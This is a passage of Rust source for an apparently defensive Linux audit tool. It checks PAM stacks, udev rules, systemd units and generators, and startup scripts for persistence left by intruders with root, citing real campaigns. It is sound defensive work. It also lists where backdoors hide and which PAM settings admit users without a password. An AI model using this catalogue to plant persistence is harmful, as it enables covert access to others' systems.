// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT
//! Persistence and tampering checks grounded in real Linux intrusions. Each looks where an
//! intruder who already has root leaves something behind, and asks the package database
//! whether a package put it there:
//!
//! | check | where | real cases |
//! |---|---|---|
//! | auth-pam-stack | PAM modules, the logins' auth stacks (see [`pamstack`]), pam_exec | Plague (Nextron, 2025), UNC3886's MEDUSA (Mandiant), Ebury, Skidmap; ATT&CK T1556.003 |
//! | persist-udev-run | udev rules that run programs | sedexp (Aon, 2024), REPTILE; ATT&CK T1546.017; CISA CM0138 |
//! | persist-systemd-units | units, the system's and users', drop-ins and generators | RotaJakiro (360 Netlab), UNC3886 (Mandiant); ATT&CK T1543.002 |
//! | persist-suspicious | cron, at, anacron, profile.d, shells' start files, motd, autostart, rc.local, network hooks, udev | Kinsing, Rocke, GoldMax; ATT&CK T1053.003, T1546.004, T1547.013, T1037 |
//! | log-shell-history | history sent nowhere | Plague sets HISTFILE=/dev/null; ATT&CK T1562.003 |
//! | priv-file-caps | file capabilities that amount to setuid | ATT&CK T1548; Elastic's setcap setuid/setgid rule |

use super::extra::{items_of, verdict};
use super::pamstack::{self, Verdict};
use super::{script, Check, Ctx, Finding, Status};
use crate::sys::suspect::{out_of_sight, programs, startup_signs};

/// Signs on a command line, split by weight: (strong, weak), as [`script`] finds them in the words
/// that run: `rm -f /tmp/x` or a hidden file as an argument is no sign. Running from a hidden
/// directory is weak (toolchains live in ~/.cargo, ~/.bun, ~/.nvm), and so is a line too long to
/// be judged to its end.
pub(crate) fn exec_signs(cmd: &str) -> (Vec<String>, Vec<String>) {
    let (mut strong, mut weak) = (Vec::new(), Vec::new());
    for s in script::judge(cmd, false) {
        let v = if s.sure { &mut strong } else { &mut weak };
        if !v.iter().any(|x| x == s.what) {
            v.push(s.what.to_string());
        }
    }
    weak.extend(out_of_sight(cmd));
    (strong, weak)
}

/// How much of one account's own files a check reads: whatever somebody puts into their home, the
/// audit root runs over it has to end. What goes past that is named, and is no pass.
const THEIRS_MAX: u64 = 1 << 20;

/// What was read of each account's files, by uid, and the files that went past [`THEIRS_MAX`].
#[derive(Default)]
struct Theirs {
    read: std::collections::HashMap<u32, u64>,
    over: std::collections::BTreeSet<String>,
}

impl Theirs {
    /// Whether `len` bytes more of `path`, which is `uid`'s, are read; root's always are.
    fn take(&mut self, uid: u32, path: &str, len: u64) -> bool {
        if uid == 0 {
            return true;
        }
        let read = self.read.entry(uid).or_default();
        *read = read.saturating_add(len);
        if *read > THEIRS_MAX {
            self.over.insert(format!("{path} (uid {uid})"));
            // the first of them is enough to look at
            if self.over.len() > 20 {
                self.over.pop_last();
            }
            return false;
        }
        true
    }

    /// The text of a file in `uid`'s home, unless they have had their share. Each counts for 1 KB at
    /// least, so that a million small ones end too.
    fn file(&mut self, ctx: &Ctx, uid: u32, path: &str) -> Option<String> {
        let len = ctx.root.stat(path)?.len;
        if self.take(uid, path, len.max(1024)) { ctx.file(path) } else { None }
    }

    /// `f`, but no pass where something was left out.
    fn finding(&self, mut f: Finding) -> Finding {
        if self.over.is_empty() {
            return f;
        }
        let what = format!("not read to the end, more than {} KB of one account's files", THEIRS_MAX >> 10);
        if f.status == Status::Pass {
            return Finding::error(format!("{what}; nothing found in the rest")).items(items_of(self.over.iter().cloned().collect(), self.over.len()));
        }
        f.items.push(format!("{what}: {}", self.over.iter().take(3).cloned().collect::<Vec<_>>().join(", ")));
        f
    }
}

/// `p` without its empty and "." parts, and each ".." taken with the part before it:
/// /usr//lib/../lib/x is /usr/lib/x.
fn plain(p: &str) -> String {
    let mut v: Vec<&str> = Vec::new();
    for c in p.split('/') {
        match c {
            "" | "." => {}
            ".." => {
                v.pop();
            }
            _ => v.push(c),
        }
    }
    format!("/{}", v.join("/"))
}

/// The first of the programs `cmd` runs that sits in a package directory although no package
/// installed it. A shell or interpreter from a package is no answer by itself: what it is given
/// to run counts as well (`/bin/sh /usr/lib/x`).
pub(crate) fn unowned_program(ctx: &Ctx, cmd: &str) -> Option<String> {
    programs(cmd).iter().map(|p| plain(p)).find(|p| package_tree(p) && ctx.root.p(p).is_file() && ctx.owner(p) == Some(None))
}

/// The basename of a path.
fn base(p: &str) -> &str {
    p.rsplit('/').next().unwrap_or(p)
}

/// Where packages put their files: a file here that no package installed is out of place (an
/// admin's own files go in /usr/local, /opt or /etc).
fn package_tree(p: &str) -> bool {
    !p.starts_with("/usr/local/") && ["/usr/", "/bin/", "/sbin/", "/lib/", "/lib64/", "/lib32/"].iter().any(|d| p.starts_with(d))
}

/// The accounts people log in to: root and regular accounts with a login shell, with their
/// homes. (name, uid, home)
pub(super) fn login_accounts(ctx: &Ctx) -> Vec<(String, u32, String)> {
    let min = ctx.uid_min();
    let mut v = Vec::new();
    for l in ctx.file("/etc/passwd").unwrap_or_default().lines() {
        let f: Vec<&str> = l.split(':').collect();
        if f.len() < 7 {
            continue;
        }
        let Ok(uid) = f[2].parse::<u32>() else { continue };
        let shell = base(f[6]);
        if (uid == 0 || (uid >= min && uid != 65534)) && !["nologin", "false", "sync", "shutdown", "halt"].contains(&shell) && f[5].starts_with('/') && f[5] != "/" {
            v.push((f[0].to_string(), uid, f[5].to_string()));
        }
    }
    v
}

// --------------------------------------------------------------------------------- PAM

/// A PAM file's lines without comments and blanks, the ones a backslash continues joined
/// (pam.conf(5): "may be extended with an escaped end of line").
pub(crate) fn pam_text(text: &str) -> Vec<String> {
    let mut v = Vec::new();
    let mut cur = String::new();
    for l in text.lines() {
        let l = l.split('#').next().unwrap_or("").trim();
        match l.strip_suffix('\\') {
            Some(s) => cur.push_str(&format!("{s} ")),
            None => {
                cur.push_str(l);
                v.push(std::mem::take(&mut cur));
            }
        }
    }
    v.push(cur);
    v.retain(|l| !l.trim().is_empty());
    v
}

/// The rules of a pam.d file: (type, control, module, arguments), `@include` and comments left
/// out, a bracketed control kept whole. libpam compares types and controls ignoring case
/// (libpam/pam_handlers.c), so both are in lower case here: `Auth Sufficient` is a rule as well.
pub fn pam_rules(text: &str) -> Vec<(String, String, String, Vec<String>)> {
    pam_lines_all(text).into_iter().filter(|r| !r.0.starts_with('@') && !r.2.is_empty()).collect()
}

/// [`pam_rules`] with the lines it leaves out: `@include FILE` as ("@include", "", FILE), and a rule
/// without a module, which is empty then.
pub(super) fn pam_lines_all(text: &str) -> Vec<(String, String, String, Vec<String>)> {
    let mut v = Vec::new();
    for l in pam_text(text) {
        let l = l.trim();
        if l.starts_with('@') {
            let mut w = l.split_whitespace();
            v.push((w.next().unwrap_or("").to_ascii_lowercase(), String::new(), w.next().unwrap_or("").to_string(), Vec::new()));
            continue;
        }
        let ty = l.split_whitespace().next().unwrap_or("").trim_start_matches('-').to_ascii_lowercase();
        let rest = l.split_once(char::is_whitespace).map(|(_, r)| r.trim_start()).unwrap_or("");
        let (ctl, rest) = if rest.starts_with('[') {
            match rest.find(']') {
                Some(i) => (rest[..=i].to_string(), rest[i + 1..].trim_start()),
                None => continue,
            }
        } else {
            let mut w = rest.splitn(2, char::is_whitespace);
            (w.next().unwrap_or("").to_string(), w.next().unwrap_or("").trim_start())
        };
        let mut w = rest.split_whitespace();
        let module = w.next().unwrap_or("").to_string();
        v.push((ty, ctl.to_ascii_lowercase(), module, w.map(str::to_string).collect()));
    }
    v
}

/// The pam.d files that authenticate people (logins, su and sudo, the shared stacks they
/// include, display managers, polkit): one of these that refuses nobody lets anyone in. Others
/// may do so on purpose (Arch's system-services, for services that authenticate nobody).
const LOGIN_STACKS: [&str; 28] = [
    "doas", "kde", "fingerprint-auth", "smartcard-auth",
    "sshd", "login", "remote", "su", "su-l", "sudo", "sudo-i", "runuser-l", "common-auth", "system-auth", "password-auth", "system-login",
    "system-local-login", "system-remote-login", "gdm-password", "gdm-autologin-x", "lightdm", "sddm", "xdm", "polkit-1", "cockpit", "passwd", "vsftpd", "other",
];

/// Why a module says yes to people without asking them for anything, if it does: these succeed
/// in the auth stack for everyone, every local account or every regular one (each module's
/// pam_sm_authenticate in <https://github.com/linux-pam/linux-pam/tree/master/modules>).
/// Err: only some people, for review.
pub(super) fn never_refuses(module: &str, args: &[String]) -> Option<Result<String, String>> {
    match module {
        "pam_permit.so" => Some(Ok("lets anyone in".into())),
        // it answers what auth= says: authselect puts `auth=authinfo_unavail` into unused stacks
        "pam_debug.so" => (!args.iter().any(|a| a.starts_with("auth=") && a != "auth=success")).then(|| Ok("lets anyone in (it is for testing PAM)".into())),
        "pam_localuser.so" => Some(Ok("lets in every account in /etc/passwd without a password".into())),
        "pam_usertype.so" => Some(Ok("lets in accounts by their kind (system or regular) without a password".into())),
        "pam_shells.so" => Some(Ok("lets in every account with a listed shell without a password".into())),
        "pam_access.so" => Some(Ok("lets in whoever access.conf doesn't refuse, without a password".into())),
        // it looks at the terminal for root only
        "pam_securetty.so" => Some(Ok("lets in every account but root without a password".into())),
        "pam_nologin.so" if args.iter().any(|a| a == "successok") => Some(Ok("lets anyone in while there is no /etc/nologin".into())),
        "pam_listfile.so" => {
            let of = |k: &str| args.iter().find_map(|a| a.strip_prefix(k)).unwrap_or("");
            Some(if of("sense=") == "deny" { Ok(format!("lets in without a password whoever {} doesn't list", of("file="))) } else { Err(format!("lets in without a password whoever {} lists", of("file="))) })
        }
        "pam_wheel.so" if args.iter().any(|a| a == "trust") => {
            let group = args.iter().find_map(|a| a.strip_prefix("group=")).unwrap_or("wheel");
            Some(Err(format!("lets in the members of the group {group} without a password")))
        }
        "pam_rhosts.so" => Some(Err("lets in whoever a .rhosts file or hosts.equiv names, without a password".into())),
        "pam_succeed_if.so" => {
            // `user ingroup nopasswdlogin` is how gdm, sddm and lightdm offer a login without a
            // password: the group is empty until an admin puts someone in it
            if args.windows(3).any(|w| w == ["user", "ingroup", "nopasswdlogin"]) {
                return None;
            }
            let who = args.windows(3).find(|w| matches!(w[0].as_str(), "user" | "ruser") && matches!(w[1].as_str(), "=" | "in" | "=~" | "ingroup"));
            Some(match who {
                Some(w) => Err(format!("lets in without a password: {}", w.join(" "))),
                None => Ok(format!("lets in without a password whoever meets: {}", args.join(" "))),
            })
        }
        // the program decides; without expose_authtok it never sees what was typed
        "pam_exec.so" if !args.iter().any(|a| a == "expose_authtok") => {
            let prog = args.iter().find(|a| a.starts_with('/')).cloned().unwrap_or_default();
            Some(if base(&prog) == "true" { Ok(format!("lets anyone in ({prog} always succeeds)")) } else { Err(format!("lets in whoever {prog} says, which isn't given the password")) })
        }
        _ => None,
    }
}

/// PAM loads only modules a package installed, from the module directories; no login's auth stack
/// lets somebody in without credentials (see [`pamstack`]); pam_exec runs only packaged programs.
pub fn pam_stack_detect(ctx: &Ctx, _: &Check) -> Finding {
    if !ctx.exists("/etc/pam.d") {
        return Finding::na("no /etc/pam.d: PAM isn't used here");
    }
    let mut bad = Vec::new();
    let mut warn = Vec::new();
    let db = ctx.owner("/etc/passwd").is_some();
    let dirs = crate::sys::pkgverify::PAM_DIRS;
    let mut loaded = Vec::new();
    for (path, file) in crate::sys::pkgverify::pam_targets(ctx) {
        if !dirs.iter().any(|d| path.starts_with(&format!("{d}/"))) {
            bad.push(format!("{file} loads {path}, outside the PAM module directories"));
        } else if ctx.owner(&path) == Some(None) {
            bad.push(format!("{file} loads {path}, which no package installed"));
        }
        loaded.push(path);
    }
    // modules sitting in the directories that no package installed and nothing loads yet
    if db {
        // merged /usr: /lib/x86_64-linux-gnu/security is /usr/lib/x86_64-linux-gnu/security
        let mut seen = std::collections::HashSet::new();
        for d in dirs {
            if !seen.insert(std::fs::canonicalize(ctx.root.p(d)).unwrap_or_else(|_| ctx.root.p(d))) {
                continue;
            }
            for n in ctx.list(d) {
                let p = format!("{d}/{n}");
                if n.ends_with(".so") && !loaded.contains(&p) && ctx.root.p(&p).is_file() && !std::fs::symlink_metadata(ctx.root.p(&p)).is_ok_and(|m| m.file_type().is_symlink()) && ctx.owner(&p) == Some(None) {
                    warn.push(format!("{p}: a PAM module no package installed (nothing loads it now)"));
                }
            }
        }
    }
    // the stacks as libpam would run them, and each rule that says yes named once
    let mut yes: std::collections::BTreeMap<(bool, String), Vec<&str>> = std::collections::BTreeMap::new();
    let mut unknown = Vec::new();
    for s in LOGIN_STACKS {
        match pamstack::judge(ctx, s) {
            Some(Verdict::LetsIn(why)) => yes.entry((true, why)).or_default().push(s),
            Some(Verdict::LetsInSome(why)) => yes.entry((false, why)).or_default().push(s),
            Some(Verdict::Unknown(why)) if !unknown.contains(&why) => unknown.push(why),
            _ => {}
        }
    }
    for ((anyone, why), mut stacks) in yes {
        stacks.sort_unstable();
        let who = format!("{why}, and nothing after or before it refuses them ({})", stacks.join(", "));
        if anyone { bad.push(who) } else { warn.push(who) }
    }
    for file in pamstack::files(ctx) {
        let rules = pam_rules(&ctx.file(&file).unwrap_or_default());
        for (_, _, module, args) in rules {
            let m = base(&module);
            if m == "pam_exec.so"
                && let Some(prog) = args.iter().find(|a| a.starts_with('/'))
            {
                let from = args.iter().position(|a| a == prog).unwrap_or(0);
                let (strong, weak) = exec_signs(&args[from..].join(" "));
                if !strong.is_empty() {
                    bad.push(format!("{file}: pam_exec runs {prog}: {}", strong.join("; ")));
                } else if !weak.is_empty() {
                    warn.push(format!("{file}: pam_exec runs {prog}: {}", weak.join("; ")));
                } else if ctx.owner(prog) == Some(None) {
                    bad.push(format!("{file}: pam_exec runs {prog}, which no package installed"));
                }
            }
        }
    }
    if bad.is_empty() && warn.is_empty() && !unknown.is_empty() {
        return Finding::error(format!("whom a login's auth stack lets in isn't known: {}", unknown[0])).items(unknown);
    }
    if !db && bad.is_empty() {
        return Finding::info("no package database to check the PAM modules against");
    }
    verdict(bad, warn, "PAM runs code no package vouches for, or lets anyone in", "PAM lets some people in without a password, or has a module no package installed", "every PAM module comes from a package, and no login's auth stack lets anybody in without credentials")
}

// --------------------------------------------------------------------------------- udev

/// Where udev reads rules, first wins by name.
const UDEV_DIRS: [&str; 5] = ["/etc/udev/rules.d", "/run/udev/rules.d", "/usr/local/lib/udev/rules.d", "/usr/lib/udev/rules.d", "/lib/udev/rules.d"];

/// A udev value after its opening quote: what it says, and what follows the closing one. `\"` is a
/// quote in it; one written e"..." has C's escapes too. None when udev can't read it either
/// (udev_rule_parse_value in
/// <https://github.com/systemd/systemd/blob/main/src/udev/udev-rules.c>).
fn udev_value(s: &str, escapes: bool) -> Option<(String, &str)> {
    let mut v = String::new();
    let mut c = s.chars();
    // a number of `n` digits at most, `all` of them needed
    let number = |c: &mut std::str::Chars, n: usize, radix: u32| {
        let d: String = c.clone().take(n).take_while(|d| d.is_digit(radix)).collect();
        (d.len() == n).then(|| c.nth(n - 1))?;
        char::from_u32(u32::from_str_radix(&d, radix).ok()?)
    };
    loop {
        match c.next()? {
            '"' => return Some((v, c.as_str())),
            '\\' if escapes => match c.next()? {
                'x' => v.push(number(&mut c, 2, 16)?),
                'u' => v.push(number(&mut c, 4, 16)?),
                'U' => v.push(number(&mut c, 8, 16)?),
                'n' | 'r' | 't' | 's' | 'a' | 'b' | 'f' | 'v' => v.push(' '),
                d @ '0'..='3' => {
                    let rest = c.as_str().get(..2).filter(|r| r.chars().all(|r| r.is_digit(8)))?;
                    v.push(char::from_u32(u32::from_str_radix(&format!("{d}{rest}"), 8).ok()?)?);
                    c = c.as_str()[2..].chars();
                }
                q @ ('\\' | '"' | '\'') => v.push(q),
                _ => return None,
            },
            '\\' if c.as_str().starts_with('"') => {
                c.next();
                v.push('"');
            }
            x => v.push(x),
        }
    }
}

/// The programs a udev rules file runs: (line number, key, the value) for RUN, RUN{program},
/// PROGRAM and IMPORT{program}; RUN{builtin} and the rest are left out. A trailing backslash
/// joins the next line, a comment line never does and is left out between joined ones.
pub fn udev_programs(text: &str) -> Vec<(usize, String, String)> {
    let mut v = Vec::new();
    let mut joined = String::new();
    let mut start = 0;
    for (i, l) in text.lines().enumerate() {
        if l.trim_start().starts_with('#') {
            continue;
        }
        if joined.is_empty() {
            start = i + 1;
        }
        if let Some(s) = l.strip_suffix('\\') {
            joined.push_str(s);
            continue;
        }
        joined.push_str(l);
        let line = std::mem::take(&mut joined);
        let mut rest = line.as_str();
        while let Some(q) = rest.find('"') {
            // KEY{attribute} OPERATOR, then i and e: compare ignoring case, escaped
            let head = &rest[..q];
            let before = head.trim_end_matches(['e', 'i']);
            let (head, escapes) = if before.ends_with('=') { (before, head[before.len()..].contains('e')) } else { (head, false) };
            let Some((value, after)) = udev_value(&rest[q + 1..], escapes) else { break };
            let key = head.rsplit(',').next().unwrap_or("").trim().trim_end_matches(['=', '+', '!', ':', '-']).trim();
            if ["RUN", "RUN{program}", "PROGRAM", "IMPORT{program}"].contains(&key) {
                v.push((start, key.to_string(), value));
            }
            rest = after;
        }
    }
    v
}

/// udev rules run only packaged programs, from nowhere odd, and don't start background jobs.
pub fn udev_run_detect(ctx: &Ctx, _: &Check) -> Finding {
    let mut seen = std::collections::HashSet::new();
    let mut bad = Vec::new();
    let mut warn = Vec::new();
    let mut rules = 0;
    for d in UDEV_DIRS {
        for n in ctx.list(d) {
            if !n.ends_with(".rules") || !seen.insert(n.clone()) {
                continue;
            }
            let file = format!("{d}/{n}");
            let Some(text) = ctx.file(&file) else { continue };
            rules += 1;
            let file_owned = ctx.owner(&file);
            for (line, key, value) in udev_programs(&text) {
                let first = value.split_whitespace().next().unwrap_or("");
                if first.is_empty() || first.starts_with('$') || first.starts_with('%') {
                    continue;
                }
                // a bare name is looked for in udev's own directory
                let prog = if first.starts_with('/') { plain(first) } else { ["/usr/lib/udev", "/lib/udev"].iter().map(|d| format!("{d}/{first}")).find(|p| ctx.exists(p)).unwrap_or_else(|| format!("/usr/lib/udev/{first}")) };
                // and what a packaged shell or starter is given to run: /bin/sh /usr/lib/udev/x
                let unowned = std::iter::once(prog.clone())
                    .chain(programs(&value).iter().map(|p| plain(p)))
                    .find(|p| ctx.root.p(p).is_file() && ctx.owner(p) == Some(None) && (file_owned == Some(None) || package_tree(p)));
                let at = format!("{file}:{line} {key}=\"{value}\"");
                let (strong, weak) = exec_signs(&value);
                let words: Vec<&str> = value.split_whitespace().collect();
                if !strong.is_empty() {
                    bad.push(format!("{at}: {}", strong.join("; ")));
                } else if !weak.is_empty() {
                    warn.push(format!("{at}: {}", weak.join("; ")));
                } else if base(&prog) == "at" || words.iter().any(|w| ["at", "/usr/bin/at"].contains(w) && value.contains("now")) {
                    bad.push(format!("{at}: schedules a job with at, which outlives udev's time limit (CISA CM0138)"));
                } else if let Some(p) = unowned {
                    // neither the rule nor its program came from a package
                    if package_tree(&p) {
                        bad.push(format!("{at}: runs {p}, which no package installed"));
                    } else {
                        warn.push(format!("{at}: runs {p}; neither it nor the rule came from a package"));
                    }
                } else if !ctx.exists(&prog) {
                    continue;
                } else if words.iter().any(|w| ["nohup", "setsid", "/usr/bin/nohup", "/usr/bin/setsid"].contains(w)) || value.trim_end().ends_with('&') {
                    warn.push(format!("{at}: starts a background job (udev kills long-running RUN programs, so this is how one escapes)"));
                }
            }
        }
    }
    if rules == 0 {
        return Finding::na("no udev rules");
    }
    verdict(bad, warn, "a udev rule runs something an intruder would", "a udev rule runs something to review", &format!("the programs {rules} udev rules files run come from packages"))
}

// --------------------------------------------------------------------------------- systemd

/// Where unit files live, system and user (the tables in systemd.unit(5)): `systemctl
/// set-property` writes system.control, systemd-run transient. What generators write under /run is
/// left out: the generators themselves are judged.
const UNIT_DIRS: [&str; 15] = [
    "/etc/systemd/system", "/etc/systemd/system.control", "/run/systemd/system.control", "/run/systemd/transient", "/run/systemd/system", "/usr/local/lib/systemd/system", "/usr/lib/systemd/system", "/lib/systemd/system",
    "/etc/systemd/user", "/run/systemd/user", "/usr/local/share/systemd/user", "/usr/share/systemd/user", "/usr/local/lib/systemd/user", "/usr/lib/systemd/user", "/lib/systemd/user",
];
/// Where a user's own unit files live, under the home.
const HOME_UNIT_DIRS: [&str; 3] = [".config/systemd/user", ".config/systemd/user.control", ".local/share/systemd/user"];
/// Where generators live: programs systemd runs at boot and at every daemon-reload, before any
/// unit, to write units.
const GEN_DIRS: [&str; 7] = ["/etc/systemd/system-generators", "/usr/local/lib/systemd/system-generators", "/usr/lib/systemd/system-generators", "/lib/systemd/system-generators", "/etc/systemd/user-generators", "/usr/local/lib/systemd/user-generators", "/usr/lib/systemd/user-generators"];

/// A unit file's lines with the continued ones joined, as systemd reads them: a backslash at the
/// end of a line joins the next one, and comment lines in between are left out
/// (systemd.syntax(7), <https://www.freedesktop.org/software/systemd/man/latest/systemd.syntax.html>).
pub(super) fn unit_lines(text: &str) -> Vec<String> {
    let mut v = Vec::new();
    let mut cur: Option<String> = None;
    for l in text.lines() {
        if l.trim_start().starts_with(['#', ';']) {
            continue;
        }
        let mut joined = cur.take().unwrap_or_default() + l;
        // an even number of backslashes is escaped ones, not a continuation
        if (joined.len() - joined.trim_end_matches('\\').len()) % 2 == 1 {
            joined.pop();
            joined.push(' ');
            cur = Some(joined);
        } else {
            v.push(joined);
        }
    }
    v.extend(cur);
    v
}

/// The commands a unit file runs: Exec*= lines with their prefixes (@ - : + ! |) taken off;
/// (line, the program, the whole command).
pub fn unit_execs(text: &str) -> Vec<(String, String, String)> {
    let mut v = Vec::new();
    for l in unit_lines(text) {
        let l = l.trim();
        let Some((k, val)) = l.split_once('=') else { continue };
        let k = k.trim();
        if !k.starts_with("Exec") || k == "ExecSearchPath" || k == "ExecPaths" {
            continue;
        }
        let cmd = val.trim().trim_start_matches(['@', '-', ':', '+', '!', '|']);
        let Some(prog) = cmd.split_whitespace().next() else { continue };
        v.push((k.to_string(), prog.to_string(), cmd.to_string()));
    }
    v
}

/// Units, the system's and each user's own, their drop-ins and generators run only packaged
/// programs (or an admin's, outside the package trees) from nowhere odd.
pub fn units_detect(ctx: &Ctx, _: &Check) -> Finding {
    let mut seen = std::collections::HashSet::new();
    let mut bad = Vec::new();
    let mut warn = Vec::new();
    let mut units = 0;
    let look = |file: &str, text: &str, bad: &mut Vec<String>, warn: &mut Vec<String>| {
        for (k, _, cmd) in unit_execs(text) {
            let (strong, weak) = exec_signs(&cmd);
            let shown = crate::util::ellipsize(&cmd, 400);
            if !strong.is_empty() {
                bad.push(format!("{file} {k}={shown}: {}", strong.join("; ")));
            } else if let Some(p) = unowned_program(ctx, &cmd) {
                bad.push(format!("{file} {k}={shown}: {p} is in a package directory, but no package installed it"));
            } else if !weak.is_empty() {
                warn.push(format!("{file} {k}={shown}: {}", weak.join("; ")));
            }
        }
    };
    // a user's own units run as that user: a hidden directory there is a toolchain's as a rule
    let homes = login_accounts(ctx).into_iter().flat_map(|(_, uid, home)| HOME_UNIT_DIRS.map(|d| (format!("{}/{d}", home.trim_end_matches('/')), Some(uid))));
    let mut share = Theirs::default();
    for (d, own) in UNIT_DIRS.iter().map(|d| (d.to_string(), None)).chain(homes) {
        // merged /usr: /lib/systemd is /usr/lib/systemd, read once
        let canon = std::fs::canonicalize(ctx.root.p(&d)).unwrap_or_else(|_| ctx.root.p(&d));
        if !seen.insert(canon) {
            continue;
        }
        let mut theirs = Vec::new();
        let all = &mut warn;
        let warn = if own.is_some() { &mut theirs } else { &mut *all };
        let uid = own.unwrap_or(0);
        for n in ctx.list(&d) {
            let file = format!("{d}/{n}");
            let is_unit = [".service", ".socket", ".timer", ".path", ".mount"].iter().any(|s| n.ends_with(s));
            if is_unit && ctx.root.p(&file).is_file() {
                let Some(text) = share.file(ctx, uid, &file) else { continue };
                units += 1;
                look(&file, &text, &mut bad, warn);
                if package_tree(&file) && ctx.owner(&file) == Some(None) && !n.contains('@') {
                    warn.push(format!("{file}: a unit in a package directory that no package installed"));
                }
            } else if n.ends_with(".d") && ctx.root.p(&file).is_dir() {
                // drop-ins can replace ExecStart= of a packaged unit
                for c in ctx.list(&file).into_iter().filter(|c| c.ends_with(".conf")) {
                    let p = format!("{file}/{c}");
                    if let Some(text) = share.file(ctx, uid, &p) {
                        look(&p, &text, &mut bad, warn);
                    }
                }
            }
        }
        // but not what couldn't be judged
        all.extend(theirs.into_iter().filter(|w| w.ends_with("out of sight")));
    }
    for d in GEN_DIRS {
        for n in ctx.list(d) {
            let p = format!("{d}/{n}");
            if !ctx.root.p(&p).is_file() {
                continue;
            }
            let target = std::fs::canonicalize(ctx.root.p(&p)).ok().and_then(|c| c.strip_prefix(&ctx.root.0).ok().map(|r| format!("/{}", r.to_string_lossy()))).unwrap_or(p.clone());
            if !startup_signs(&target).is_empty() {
                bad.push(format!("{p} -> {target}: a generator kept in a temporary or hidden place"));
            } else if ctx.owner(&target) == Some(None) {
                if package_tree(&p) {
                    bad.push(format!("{p}: a generator in a package directory that no package installed (it runs at every boot, before any unit)"));
                } else {
                    warn.push(format!("{p}: a generator no package installed (it runs at every boot and daemon-reload, before any unit)"));
                }
            }
        }
    }
    if units == 0 {
        return Finding::na("no systemd unit files");
    }
    share
        .finding(verdict(bad, warn, "a unit or generator runs something no package vouches for", "a unit or generator to review", &format!("the programs {units} unit files run come from packages or an admin's own directories")))
        .unless_blocked(ctx.blocked(crate::sys::preload::homes(&ctx.root).iter().map(|h| format!("{h}/.config/systemd/user"))))
}

// --------------------------------------------------------------------------------- startup items

/// Folders whose scripts DHCP clients and pppd run as root when an address comes or goes
/// (dhclient-script(8), pppd(8)), and single files read the same way (dhcpcd-run-hooks(8)).
const LINK_HOOK_DIRS: [&str; 6] = ["/etc/dhcp/dhclient-enter-hooks.d", "/etc/dhcp/dhclient-exit-hooks.d", "/etc/dhcp/dhclient.d", "/etc/ppp/ip-up.d", "/etc/ppp/ip-down.d", "/etc/ppp/ipv6-up.d"];
const LINK_HOOK_FILES: [&str; 7] = ["/etc/dhcp/dhclient-enter-hooks", "/etc/dhcp/dhclient-exit-hooks", "/etc/dhcp/dhclient-up-hooks", "/etc/dhcpcd.enter-hook", "/etc/dhcpcd.exit-hook", "/etc/ppp/ip-up.local", "/etc/ppp/ip-down.local"];

/// The files a shell reads on its own besides [`SYSTEM_RC`] and [`USER_RC`].
const MORE_SYSTEM_RC: [&str; 6] = ["/etc/bash.bash_logout", "/etc/zsh/zprofile", "/etc/zsh/zlogin", "/etc/zsh/zlogout", "/etc/zprofile", "/etc/zlogin"];
const MORE_USER_RC: [&str; 6] = [".bash_logout", ".zlogin", ".zlogout", ".xprofile", ".xsession", ".xinitrc"];

/// A shell script's text; None for a script of another language and for a program, which can't be
/// read as commands. A NUL in its first line makes it a program to a shell; one further on is left
/// out, as a shell does (check_binary_file in bash's general.c), and `true` says there was one.
fn shell_text(text: String) -> Option<(String, bool)> {
    let first = text.lines().next().unwrap_or("");
    if first.contains('\0') || first.strip_prefix("#!").is_some_and(|s| !s.split(['/', ' ']).any(|w| ["sh", "bash", "dash", "zsh", "ksh", "ash", "run-parts"].contains(&w))) {
        return None;
    }
    let nul = text.contains('\0');
    Some((if nul { text.replace('\0', "") } else { text }, nul))
}

/// Nothing that starts by itself (cron, at, anacron, periodic scripts, profile.d, motd, desktop
/// autostart, rc.local, udev in /etc, network and login hooks, shells' start files) runs from a
/// temporary or hidden place, downloads and runs something, decodes base64 or looks like a
/// reverse shell. Of a shell script every command is judged, not only the one Startup shows.
pub fn suspicious_detect(ctx: &Ctx, _: &Check) -> Finding {
    use crate::sys::startup::{autostart_items, scheduled_items, ItemKind};
    let all: Vec<_> = autostart_items(&ctx.root, ctx.family).into_iter().chain(scheduled_items(&ctx.root, ctx.family)).collect();
    let mut bad = Vec::new();
    let mut warn = Vec::new();
    let mut share = Theirs::default();
    // the scripts among them, to their last line, and those Startup doesn't list. That a start file
    // runs something from a hidden directory is no sign: every toolchain adds such a line
    let mut scripts: Vec<(&str, String, bool, u32)> = all
        .iter()
        .filter(|i| i.enabled && matches!(i.kind, ItemKind::Periodic | ItemKind::LoginScript | ItemKind::RcLocal | ItemKind::NetHook | ItemKind::MotdScript | ItemKind::CloudInit | ItemKind::SshRc))
        .map(|i| (i.kind.label(), i.path.clone(), true, ctx.root.stat(&i.path).map_or(0, |m| m.uid)))
        .collect();
    let hooks = LINK_HOOK_DIRS.iter().flat_map(|d| ctx.list(d).into_iter().map(move |n| format!("{d}/{n}"))).chain(LINK_HOOK_FILES.map(str::to_string));
    scripts.extend(hooks.map(|p| ("network hook", p, true, 0)));
    let own = login_accounts(ctx).into_iter().flat_map(|(_, uid, home)| USER_RC.iter().chain(&MORE_USER_RC).map(|f| (format!("{}/{f}", home.trim_end_matches('/')), uid)).collect::<Vec<_>>());
    scripts.extend(SYSTEM_RC.iter().chain(&MORE_SYSTEM_RC).map(|p| (p.to_string(), 0)).chain(own).map(|(p, uid)| ("shell start file", p, false, uid)));
    let mut read = std::collections::HashSet::new();
    for (label, path, hidden, uid) in scripts {
        let Some((text, nul)) = share.file(ctx, uid, &path).and_then(shell_text) else { continue };
        for s in script::judge(&text, true) {
            if !s.sure && s.what == script::HIDDEN && !hidden {
                continue;
            }
            let shown = crate::util::ellipsize(text.lines().nth(s.line.saturating_sub(1)).unwrap_or("").trim(), 120);
            let line = format!("{label} {path}:{}: {}: {shown}", s.line, s.what);
            if s.sure { bad.push(line) } else { warn.push(line) }
        }
        if nul {
            warn.push(format!("{label} {path}: has NUL bytes in it, which a shell passes over and a reader takes for a program's"));
        }
        warn.extend(out_of_sight(&text).map(|w| format!("{label} {path}: {w}")));
        read.insert(path);
    }
    // the others by the command Startup shows
    for it in all.iter().filter(|i| !read.contains(&i.path) || matches!(i.kind, ItemKind::Cron | ItemKind::AtJob | ItemKind::Anacron)) {
        let uid = ctx.root.stat(&it.path).map_or(0, |m| m.uid);
        if !share.take(uid, &it.path, (it.name.len() + it.detail.len()).max(1024) as u64) {
            continue;
        }
        // cron and at items carry the command as their name, the others in the detail
